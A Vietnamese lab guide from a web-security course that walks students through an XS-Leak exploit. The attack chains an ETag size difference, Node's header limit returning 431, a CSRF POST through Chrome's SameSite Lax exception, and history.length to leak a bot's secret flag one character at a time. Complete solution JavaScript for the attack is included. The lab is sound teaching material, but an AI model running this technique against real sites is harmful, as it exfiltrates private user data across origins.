# CP2 — Leak flag cross-site qua oracle 431 (khai thác)

## Sinh viên học được gì

- Cách biến chênh lệch **1 byte** của ETag (CP1) thành một **oracle nhị phân** đọc được từ `attacker.test`, mà **không** đọc bất kỳ header/body nào của victim.
- Vì sao cần **cross-site thật** + ngoại lệ **SameSite=Lax-cho-POST-2-phút**: nếu attacker cùng site, hoặc không CSRF được, chuỗi này sập.
- Cách tự dựng exploit từ skeleton và **tự chứng minh** bằng flag rò ra, không tin miệng.

Kết thúc CP2 bạn phải trả lời được: *"attacker suy ra 431-hay-không bằng cách nào khi không đọc được response, và vì sao điều đó chỉ chạy được khi cross-site?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến oracle chạy được

Thứ cần xác nhận: **kích thước response phụ thuộc trạng thái riêng tư (note flag) có thể bị đọc gián tiếp từ site khác**. Bốn điều kiện phải đồng thời đúng, mỗi cái neo vào một chỗ:

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| ETag phụ thuộc kích thước | `victim/index.js` (ETag mặc định) | Primitive từ CP1: body qua `0x1000` → `If-None-Match` dài thêm 1 byte |
| Cross-site thật | `infra/dns/Corefile`: `attacker.test` ≠ `victim.test` | SameSite mới có nghĩa; nếu cùng site, oracle này vô nghĩa (bản lab cũ sai ở đây) |
| Cookie Lax + ngoại lệ Lax-POST-2min | `victim/index.js` (không set `sameSite`) | Điều hướng GET top-level mang cookie bot; CSRF `POST /new` mang cookie nếu cookie mới < 2 phút |
| Giới hạn header ~16 KiB | Node HTTP mặc định (victim) | Nhồi `pad` + `If-None-Match` dài thêm 1 byte → vượt giới hạn → **431** |

Vì sao chuỗi khớp: nếu ký tự đoán **đúng**, note flag khớp query → thêm 1 `<li>` → body vượt `0x1000` → `If-None-Match` dài thêm 1 byte → tại ngưỡng `pad` đã hiệu chỉnh, request vượt 16 KiB → **431**. Nếu **sai**, body nhỏ hơn → không vượt → **200/304**. Attacker phân biệt 431/200 mà **không đọc response** — bằng `history.length` (đọc được cross-origin).

Chuẩn bị:

```bash
cd lab/lab06-etag-length-leak
docker compose up -d            # cả stack: dns, web, attacker, bot, browser
docker compose ps              # chờ tất cả healthy
```

> **Nộp URL cho bot trong GUI.** Mở `http://127.0.0.1:3001` → điều hướng
> `http://bot.test:1337/` → nhập URL exploit → **Report**. Bot mở một
> `browserContext` cô lập, tạo flag note trong session của **chính nó**, rồi ghé URL
> bạn nộp và chạy JS exploit trong ~60s (rate-limit 3/phút).

---

## 1b. Self-test (Cách A) — chạy thử trước khi submit bot

**Nhớ kiến trúc:** exploit **là JS chạy trong browser**, không phải "gọi endpoint". Attacker server chỉ *thụ động*: phục vụ trang exploit + thu beacon `/debug /leak /flag` (ghi log). Cuộc tấn công chạy trong **browser đang giữ session có note bí mật**. Bot chỉ **load trang** để JS chạy trong session của bot; bạn cũng chạy được JS đó trong **session của chính mình** để tự kiểm.

**Vì sao self-test được:** oracle rò note trong session của browser đang chạy. Tự trồng 1 note đã biết → chạy exploit → panel phải rò đúng note đó. Đạt rồi mới nộp bot (khỏi tốn lượt rate-limit 3/phút).

**Các bước (trong GUI Chromium):**

1. Mở `http://victim.test` → tạo note ví dụ `FLAG{selftest}` qua form victim. POST này **same-site** → chắc chắn vào session của bạn. (Chỉ dùng ký tự `[a-z_]` trong ngoặc cho giống flag thật.)
2. **Trong ~2 phút** (còn ngoại lệ Lax-POST) → mở `http://attacker.test/solution?known=FLAG{` (hoặc `/` sau khi bạn điền xong) → bấm **Start**. GUI chặn popup không do click, nên cần Start; Start cũng để bạn chạy *sau khi* đã trồng note.
3. Xem **panel** (góc phải, luôn hiện): từng ký tự `HIT (431)` / `miss (200)`, `threshold`, và `known` dựng dần. `known` khớp `FLAG{selftest` ⇒ oracle của bạn chạy đúng.
4. Đạt rồi → **nộp URL cho bot** (Report ở `bot.test:1337`): bot mở session cô lập giữ **flag thật**, **load trang exploit của bạn** (JS tự chạy, bot không bấm Start), rò flag thật → xem `docker compose logs attacker`.

> **Skeleton chưa điền** → `run()` (B4) ném lỗi; panel hiện dòng `TODO(cp2) B4...` và không rò gì. Đúng như mong đợi.

> **Lưu ý:** tiền tố không còn mặc định trong code — phải mở URL kèm `?known=FLAG{`. Thiếu param → panel báo lỗi, không chạy.

> **Mỗi lần self-test = MỘT cửa sổ ẩn danh dùng-một-lần (đừng xoá cookie thủ công).**
> Vòng lặp chuẩn:
> 1. `Ctrl+Shift+N` mở cửa sổ ẩn danh mới → cookie tươi (cửa sổ Lax-POST 2 phút bắt đầu lại).
> 2. Mở `http://victim.test` → tạo note **ngắn + ký tự khác nhau** (vd `abc`) — chuỗi lặp
>    như `qweqwe` chậm, dễ nhiễu; note ngắn thường leak xong **trước 2 phút**.
> 3. Mở `http://attacker.test/solution?known=FLAG{` → **Start** **một lần**, xem panel.
> 4. Xong (hoặc hết 2 phút): **đóng cửa sổ ẩn danh** (`Ctrl+Shift+W`) rồi quay lại bước 1.
>    Đóng incognito **tự xoá sạch cookie** → khỏi vào DevTools xoá tay.
>
> Đây đúng là "context tươi" mà **bot** làm mỗi visit (`browserContext` mới) — bạn mô phỏng
> bằng incognito. Đừng chạy chồng nhiều lần trong cùng session: `prepare()` nhồi note đệm và
> không dọn → response lệch calibration → **431 giả → rò sai** (vd `qweqwe` ra `qwek`).

> **Vì sao note "biến mất" sau 2 phút — và vì sao KHÔNG cần cứu nó.** `prepare()` nhồi note
> bằng **CSRF POST cross-site**, chỉ mang cookie khi cookie **< 2 phút** (ngoại lệ
> Lax-allowing-unsafe của Chrome — neo vào lúc tạo cookie, **F5/điều hướng không reset**;
> không phải maxAge, không nới bằng tăng thời hạn; set `SameSite=None`/`Strict` sẽ phá lỗ
> hổng của lab). Sau 2 phút, POST `/new` tới victim **không còn cookie** → victim
> (`saveUninitialized:true`) **tạo session mới + Set-Cookie mới**, trình duyệt nuốt cookie
> đó → **đè session chứa note** → F5 thấy trống. **Nhưng** kể cả giữ được note, cookie của
> nó cũng đã **quá 2 phút** nên `prepare()` vẫn hỏng — note cũ **vô dụng**. ⇒ Không cứu note;
> mỗi lần thử coi như **dùng-một-lần**: hết 2 phút thì đóng incognito, mở mới, trồng lại note,
> chạy `?known=<phần đã rò>`. Muốn rò **full một mạch**: dùng **bot** (Report) — headless nhanh,
> mỗi visit một context tươi — đừng dựa self-test GUI.

### Output requirement — kiểm từng block (self-test)

Trồng note `FLAG{selftest}` (thân chỉ `[a-z_]` như flag thật — charset oracle là `[a-z_]`), mở `?known=FLAG{`, rồi đối chiếu.

| Block | Kết quả đúng phải thấy |
| --- | --- |
| B1 `prepare` | Response `GET /?query=<prefix>` (cùng session) phình sát 4096B (DevTools>Network Content-Length ≈ 4096). Sai → B2 không bao giờ ra 431. |
| B2 `got431` | Pad lớn → `true`, panel `diff=2 HIT (431)`; pad nhỏ → `false`, `diff=3 miss (200)`. Luôn cùng kết quả bất kể pad ⇒ sai. |
| B3 `getThreshold` | Trả số trong `(10000, 18000)`; panel `threshold: len=<n> → <ngưỡng>`; ổn định quanh 1 giá trị khi chạy lại. |
| B4 `run` | Panel `known` dựng dần tới `FLAG{selftest`; status `done`; `docker compose logs attacker` có `{ known: ... }` tăng dần rồi `{ flag: 'FLAG{selftest}' }`. |

---

## 2. Payload — exploit dựng gì và vì sao chui qua được

```text
# trong GUI, nộp cho bot:
http://attacker.test/?known=FLAG{
```

Trang exploit (`attacker/public/index.html`) chạy trong browser bot. Nó **không** là chuỗi ma thuật — là chuỗi thao tác đúng cơ chế, mỗi bước có lý do:

1. **`prepare(prefix)`** — CSRF `POST /new` tạo note đệm để nhồi **response** search khớp `prefix` tới sát `0x1000`. Khai thác ngoại lệ Lax-POST-2min (cookie flag của bot vừa tạo < 2 phút) nên POST cross-site vẫn mang cookie bot.
2. **`pad` query** — phình **request** (URL) tới sát giới hạn header Node.
3. **`got431(prefix, padLength)`** — điều hướng cửa sổ đo tới victim **2 lần** (lần 2 gửi `If-None-Match`), rồi về `about:blank`, đọc `history.length`. Điều hướng thất bại (431) **không** tạo history entry → `diff===2`; thành công → `diff===3`.
4. **`getThreshold()`** — binary search ngưỡng `pad` bằng baseline `known+"X"` ("X" không thể là ký tự flag `[a-z_]`) → ngưỡng nền không có đóng góp của flag.
5. **Vòng lặp** — tại ngưỡng đó, thử từng ký tự; ký tự nào gây 431 là ký tự flag; `sendBeacon("/leak", known)`; lặp tới hết → `sendBeacon("/flag", known+"}")`.

Vì sao có tác dụng: victim bật ETag phụ thuộc kích thước và cookie Lax; attacker chỉ **dùng đúng các cơ chế đó** từ một site khác. Không đọc response — chỉ đọc `history.length` của cửa sổ mình mở.

Output mong đợi (theo dõi `docker compose logs -f attacker`):

```text
{ known: 'FLAG{l' }
{ known: 'FLAG{lu' }
...
{ flag: 'FLAG{lumiose_city}' }
```

> **Scope:** chỉ viết lại exploit `attacker/public/index.html`. `infra/bot/` là admin
> nạn nhân (hạ tầng cố định, giữ flag) — **không** sửa; sửa bot = phá mô hình đe dọa
> (attacker không kiểm soát nạn nhân, không đọc được response).

> **`attacker/public/index.html` là skeleton bạn phải hoàn thành.** Bốn block
> `TODO(cp2) B1..B4` đang ném lỗi; chạy skeleton (nộp `http://attacker.test/?known=FLAG{`)
> sẽ **không rò gì**. Tự viết từ gợi ý; kẹt thì xem "Đáp án" dưới đây, dán vào,
> `docker compose build attacker && docker compose up -d attacker`, rồi Report lại.
> Muốn đối chiếu bản chạy sẵn: nộp `http://attacker.test/solution?known=FLAG{`
> (hoặc `AUTO_REPORT=1 EXPLOIT_PATH=/solution docker compose up -d --force-recreate attacker`).
> `createNote` được để sẵn làm ví dụ mẫu — học nó để viết `prepare`.

### Đáp án — các block của CP2

Nguồn đầy đủ: `attacker/public/index.solution.html`.

**B1 — `prepare` (nhồi response tới sát `0x1000`):**

```js
const initialLen = 3570;                                 // body rỗng (đo /?query=<no-match>)
const part = "\n        <li>" + "</li>\n      ";          // wrapper mỗi note
const prepared = new Set();
const prepare = async (prefix) => {
  if (prepared.has(prefix)) return;                       // chỉ nhồi 1 lần/prefix
  prepared.add(prefix);
  let len = initialLen;
  while (16 ** 3 - len - part.length - 1 > 0) {           // tới sát 0x1000
    const note = prefix.padEnd(Math.min(1024, 16 ** 3 - len - part.length - 1), "*");
    len += note.length + part.length;
    await createNote(note);                               // CSRF POST /new (Lax-POST-2min)
  }
};
```

**B2 — `got431` (oracle qua `history.length`):**

```js
const got431 = async (prefix, padLength) => {
  await prepare(prefix);
  const nonce = (Math.random() + "").padEnd(20, "0");
  const url = getUrl(prefix, padLength, nonce);
  const len1 = win.history.length;
  win.location = url;      await sleep(STEP);              // nav 1: 200 + cache ETag
  win.location = url;      await sleep(STEP);              // nav 2: gửi If-None-Match
  win.location = "about:blank"; await sleep(STEP);
  const len2 = win.history.length;
  const diff = len2 - len1;                               // 431 => 2 ; 200 => 3
  if (len2 > 45) { win.close(); win = open("about:blank"); await sleep(STEP); } // cap 50
  debug({ prefix, len1, len2, diff });
  return diff === 2;
};
```

**B3 — `getThreshold` (binary search ngưỡng pad, baseline `known+"X"`):**

```js
let left = 10000, right = 18000;
const getThreshold = async () => {
  // GUI (nhiễu): re-calibrate toàn dải mỗi vị trí (tránh ngưỡng trôi -> vị trí sâu miss).
  // Bot (sạch): giữ nudge gốc cho nhanh.
  if (!navigator.webdriver) { left = 10000; right = 18000; }
  left -= 50;
  while (right - left > 1) {
    const mid = (right + left) >> 1;
    if (await got431(known + "X", mid)) right = mid;      // "X" không là ký tự flag
    else left = mid;
  }
  return left;
};
```

**B4 — vòng lặp chính (rò từng ký tự):**

```js
async function run() {
  while (true) {
    const threshold = await getThreshold();
    debug({ length: known.length, threshold });
    let exists = false;
    for (const c of CHARS) {
      if (!(await got431(known + c, threshold))) continue;  // miss nhanh
      // xác nhận lại: 431 giả (nhiễu, nhất là trong GUI) hiếm khi lặp -> cần >=2/3
      let hits = 1;
      for (let i = 0; i < 2; i++) if (await got431(known + c, threshold)) hits++;
      if (hits < 2) continue;                               // 1/3 -> false positive, bỏ
      known += c; exists = true;
      navigator.sendBeacon("/leak", known);
      break;
    }
    if (!exists) {   // không ký tự nào khớp -> hết chuỗi HOẶC hết cửa sổ Lax-POST 2 phút
      addRow("", "", "Dừng ở known=" + known + ". Nếu chưa hết note: mở session mới + ?known=" + known, "msg");
      break;
    }
  }
  navigator.sendBeacon("/flag", known + "}");
}
// KHÔNG gọi run() ở đây — scaffold tự chạy: bot auto khi load, GUI qua nút Start.
```

---

## 3. Kết quả — nhìn vào log/flag và nó chứng minh điều gì

Bằng chứng end-to-end nằm ở log attacker (`docker compose logs attacker`):

| Kiểm tra | PASS cần thấy | Chứng minh điều gì |
| --- | --- | --- |
| Bot ghé URL exploit | `start/end: http://attacker.test/...` | bot chạy JS attacker cross-site |
| Beacon `/leak` tiến dần | `{ known: 'FLAG{l' }` → `…lum…` | oracle 431/200 phân loại đúng từng ký tự |
| Beacon `/flag` | `{ flag: 'FLAG{lumiose_city}' }` | rò **toàn bộ** flag của bot |
| Skeleton chưa điền | **0** beacon `/leak` | đúng: skeleton ném TODO, không rò |

**Đối chứng để thấy điểm khác biệt:**

- **Cùng site** (bản lab cũ `localhost:5006` vs `:5106`): SameSite không phân biệt → mọi cookie tự do → mất luôn bài toán "làm sao mang session bot"; đồng thời không tái hiện được ràng buộc thực tế. Cross-site mới đúng mô hình đe dọa.
- **Không CSRF được** (ví dụ `sameSite: 'strict'` hoặc token chống CSRF): `prepare` không tạo được note đệm trong session bot → không nhồi response tới ranh giới → oracle vô hiệu.
- **Không có validator phụ thuộc kích thước** (`no-store`/tắt ETag): lần nav 2 không gửi `If-None-Match` → không có chênh 1 byte → không 431. (Đây là hướng vá — plan riêng.)

**Ý nghĩa an ninh + tàng hình.** Attacker **không** đọc được response body, headers, status, ETag, Content-Length của victim. Nó chỉ quan sát `history.length` của cửa sổ **mình** mở và suy ra 431/200. Đó là XS-Leak: rò trạng thái riêng tư (một note bí mật có tồn tại/khớp hay không) qua hiệu ứng phụ của browser, không phá Same-Origin Policy. Một bộ giám sát phía victim chỉ thấy các request search bình thường — không thấy "cuộc rò từng ký tự" đang diễn ra từ site khác.

---

## Bài nộp và kết luận

Nộp: log attacker cho thấy chuỗi `{ known: … }` tiến dần tới `{ flag: 'FLAG{…}' }`; xác nhận skeleton chưa điền **không** rò gì; kèm một câu kết **giải thích tại sao**: chênh lệch 1 byte của `If-None-Match` (do body vượt `0x1000` khi ký tự đoán đúng) đẩy request qua giới hạn header Node thành **431**, và attacker đọc được 431-hay-không qua `history.length` cross-origin — chỉ khả thi vì cross-site thật + cookie Lax mang được session bot, chứ attacker không hề đọc response của victim.
